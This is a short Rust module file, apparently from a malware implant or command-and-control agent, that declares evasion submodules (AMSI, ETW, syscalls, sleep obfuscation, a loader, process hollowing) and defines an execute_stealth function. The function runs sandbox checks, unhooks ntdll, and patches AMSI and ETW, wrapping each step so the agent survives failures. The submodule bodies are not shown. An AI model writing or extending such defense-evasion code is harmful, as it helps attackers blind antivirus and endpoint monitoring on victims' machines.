pub mod environment;
pub mod amsi;
pub mod etw;
pub mod syscalls;
pub mod api;
pub mod sleep;
pub mod loader;
pub mod strings;
pub mod hollow;

pub fn execute_stealth() {
    // FIX #4: Guard each evasion step independently.
    // If one crashes (e.g., bad pointer in AMSI patch), the agent continues.
    
    let _ = std::panic::catch_unwind(|| {
        crate::trace("[EVASION] Running environment checks...");
        environment::run_evasion_checks();
    });
    
    // Layer 1: Integrity
    let _ = std::panic::catch_unwind(|| {
        crate::trace("[EVASION] Unhooking ntdll...");
        unsafe { syscalls::unhook_ntdll(); }
    });
    
    // Layer 2: Bypass — these may fail gracefully if DLL not loaded
    let _ = std::panic::catch_unwind(|| {
        crate::trace("[EVASION] Patching AMSI...");
        amsi::patch_amsi();
    });
    
    let _ = std::panic::catch_unwind(|| {
        crate::trace("[EVASION] Patching ETW...");
        etw::patch_etw();
    });
    
    // Further layers are called contextually (syscalls, api resolution, sleep)
}
